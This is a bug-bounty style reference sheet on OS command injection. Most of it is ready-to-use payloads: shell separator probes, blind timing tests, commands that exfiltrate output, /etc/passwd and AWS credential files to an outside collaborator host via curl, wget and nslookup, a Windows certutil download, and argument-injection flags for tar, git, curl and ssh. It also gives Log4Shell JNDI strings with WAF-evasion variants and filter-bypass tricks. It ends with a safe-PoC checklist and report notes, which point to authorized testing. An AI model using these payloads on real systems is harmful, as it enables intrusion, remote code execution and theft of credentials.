# OS Command Injection — Deep Reference

> Input reaches a shell (`system`, `exec`, `popen`, backticks, `Runtime.exec`, `child_process.exec`,
> `subprocess` with `shell=True`) **or** is appended to a CLI invocation as an argument. Two flavors:
> **shell-metachar injection** (a shell parses your string) and **argument/flag injection** (no shell, but
> you smuggle an extra CLI flag). Includes Log4Shell / JNDI as a special remote-class-load case.

---

## WHERE IT LIVES (sink discovery)

```
"Network tools"          ping / traceroute / nslookup / dig / whois / host / mtr   ← host=, ip=, target=
URL fetchers             curl / wget / ffmpeg / youtube-dl                          ← url=, src=, feed=
Archive / file ops       tar / unzip / 7z / gzip / cp / mv / convert                ← filename, path=
VCS                      git clone / fetch / ls-remote / archive                    ← repo, branch, ref
Media / docs             ffmpeg / convert(ImageMagick) / gs / soffice / pandoc      ← upload pipeline
PDF / report gen         wkhtmltopdf / phantomjs / latex                            ← template/filename
DNS / mail               sendmail / mail -t                                          ← to=, subject=
Monitoring / SNMP        snmpget / nmap wrappers                                     ← device IP/host
Webhooks / health        admin "test connection" buttons                            ← endpoint URL/host
```

**White-box source signals (grep the codebase / decompiled app)**:
```
PHP:     system( exec( shell_exec( passthru( proc_open( popen( `backticks` preg_replace('/e')
Python:  os.system( os.popen( subprocess.*(..., shell=True) commands.getoutput( eval( exec(
Node:    child_process.exec( execSync( eval( `template ${userInput}` in a command string
Java:    Runtime.getRuntime().exec( ProcessBuilder( ScriptEngine.eval(
Ruby:    system( exec( `backticks` %x{} open("|cmd") Kernel#eval
Go:      exec.Command("sh","-c", userInput)   ← the "sh -c" is the tell
```
The dangerous pattern everywhere: **user string concatenated into a command line**, or passed to a shell
interpreter (`sh -c`, `cmd /c`, `bash -c`).

---

## DETECTION LADDER (fire in order, URL-encode as needed)

```bash
# 1. Separators — does extra output / error / delay appear?
;id
| id
|| id
& id
&& id
`id`
$(id)
%0aid           # newline (bypasses many "blocked ; | &" filters)
%0d%0aid
\nid

# 2. Context probes (already-quoted contexts):
"; id; "
'; id; '
"|id|"
')||id||('

# 3. Blind timing confirm (no output channel):
;sleep 10
& ping -c 10 127.0.0.1 &      # ~10s on Linux
&& timeout 10                 # Windows
%0asleep%2010
```

**Interpretation**: consistent +10s on `sleep 10` (and ~0s on `sleep 0`) across 3 tries = injection. A
500/extra-output on `;id` but normal on plain `id` text = shell metachar parsed.

---

## BLIND → OOB PROOF (the proof layer — preferred)

```bash
# Linux — exfil command output via DNS / HTTP to your Collaborator:
;nslookup `whoami`.CB.oast.fun
;curl http://CB.oast.fun/$(id|base64)
;wget -qO- http://CB.oast.fun/$(hostname)
;ping -c1 `id|tr ' :()' '....'`.CB.oast.fun
$(curl http://CB.oast.fun/`whoami`)

# DNS-only egress (HTTP blocked) — chunk output into a label:
;X=$(id|base64|tr -d '=');nslookup $X.CB.oast.fun

# Windows:
& nslookup %USERNAME%.CB.oast.fun &
& certutil -urlcache -split -f http://CB.oast.fun/ x &
& powershell -c "Resolve-DnsName $env:COMPUTERNAME'.CB.oast.fun'" &
| for /f %i in ('whoami') do nslookup %i.CB.oast.fun
```

**Canary file read (alternative proof)**:
```bash
;curl http://CB.oast.fun/$(cat /etc/hostname)
;curl --data @/etc/passwd http://CB.oast.fun/   # shows file-read capability (use harmless /etc/hostname in report)
;curl http://CB.oast.fun/$(cat ~/.aws/credentials 2>/dev/null|base64)   # prove cloud-cred reach (do NOT exfil real keys in report — show existence)
```

---

## ARGUMENT / FLAG INJECTION (no shell metachars parsed)

When the app safely passes args to `execve` (no `sh -c`) but lets your value become a **standalone token**,
inject a dangerous flag instead of a command:

```
tar    --use-compress-program=<cmd>     → runs arbitrary program
       --to-command=<cmd> / -I<cmd>
curl   --output /path / -o /path        → arbitrary file write (→ webshell/overwrite)
       --config /etc/passwd             → read file (SSRF/LFI)
wget   --output-document=/path -o /path → write
       --use-askpass=<cmd>              → exec
zip    --unzip-command=<cmd> / -TT      → exec on test
git    --upload-pack=<cmd>              → exec on clone/ls-remote (GitLab ▲777)
       -c core.fsmonitor=<cmd>
       -c protocol.ext.allow=always ext::sh -c <cmd>
ssh    -oProxyCommand=<cmd>             → exec
find   -exec <cmd> {} ;                 → exec
ImageMagick  -write /path/shell.php     → write via convert
rsync  -e 'sh -c <cmd>'                 → exec
```

**Probe**: does the parameter let a leading `-`/`--` through? Try `target=--help` or `file=-v` — if the
tool prints help/version, your token reached `argv` as a flag → escalate to a write/exec flag above.

---

## LOG4SHELL / JNDI (CVE-2021-44228 and friends)

Any value that gets **logged** by a vulnerable Log4j 2 can trigger a JNDI lookup → remote class load.

```
# Drop into EVERY logged field (rotate the CB token per field for attribution):
${jndi:ldap://CB.oast.fun/x}
${jndi:dns://CB.oast.fun/x}
${jndi:rmi://CB.oast.fun/x}

# Common injection points (these get logged):
User-Agent: ${jndi:ldap://CB.oast.fun/ua}
X-Forwarded-For: ${jndi:ldap://CB.oast.fun/xff}
Referer / X-Api-Version / Authorization
username / search / any reflected-or-logged form field

# WAF-evasion obfuscation (still resolves):
${${::-j}${::-n}${::-d}${::-i}:ldap://CB.oast.fun/x}
${${lower:j}ndi:${lower:l}dap://CB.oast.fun/x}
${jndi:${lower:l}${lower:d}ap://CB.oast.fun/x}
```
A **DNS hit** at Collaborator proves the lookup fired (candidate RCE). Escalating to code load needs an
LDAP/RMI server (e.g. JNDIExploit) — for a bounty PoC the DNS callback + version evidence usually suffices;
note capability and stop.

---

## FILTER / WAF BYPASS (when separators are stripped)

```bash
# Spaces filtered:
{cat,/etc/hostname}            # brace expansion
cat$IFS/etc/hostname           # IFS
cat</etc/hostname              # redirection
X=$'\x20';cat${X}/etc/hostname

# Keyword filtered (e.g. "id", "cat", "curl"):
i''d / i\d / c"a"t / w'h'oami  # quote/backslash splitting
$(printf "\151\144")           # octal id
$@id / id${IFS}                # noop expansions
$(rev<<<'di')                  # reverse
echo aWQ=|base64 -d|sh         # base64

# Command separators alt:
%0a (newline)  %0d  %09 (tab)  ${IFS}  ;  |  ||  &&  \n
# Comma in $() :  $(IFS=,;`cat<<<id,`)
```

---

## REAL-REPORT CALLOUTS

- **Razer ▲676** — OS command injection in `ws-lookup` via the **IP parameter** at
  `sea-web.gold.razer.com/lab/`. A diagnostic "network tool" shelling out to `ping`/`nslookup` is *the*
  canonical door — always test host/ip params on any lookup/diagnostic feature.
- **Ubiquiti ▲552** — unauthenticated command execution → privilege escalation **user → SYSTEM**. Unauth
  cmd-exec on an appliance/agent is maximum impact; check management/agent endpoints.
- **GitLab ▲777** — **git flag injection**: a controllable git ref/option let `--upload-pack`/`-c` smuggle
  a command → local file overwrite → RCE. The argument-injection pattern, not metachars.
- **X / xAI $20,160** — potential **pre-auth** RCE on the VPN edge. Pre-auth multiplies bounty; probe
  unauthenticated surfaces first.

---

## SAFE-PoC CHECKLIST

```
[ ] Only read-only commands (id / whoami / hostname / uname / cat /etc/hostname)
[ ] Unique CB subdomain per parameter → clean attribution
[ ] Re-tested 3× for consistency (timing) before claiming
[ ] Confirmed it's exec, not SSRF — callback carries command OUTPUT, not just a hit
[ ] No writes outside /tmp, no real-user data, no destructive ops
[ ] Captured the Collaborator log line (timestamp + token + output) for the report
```
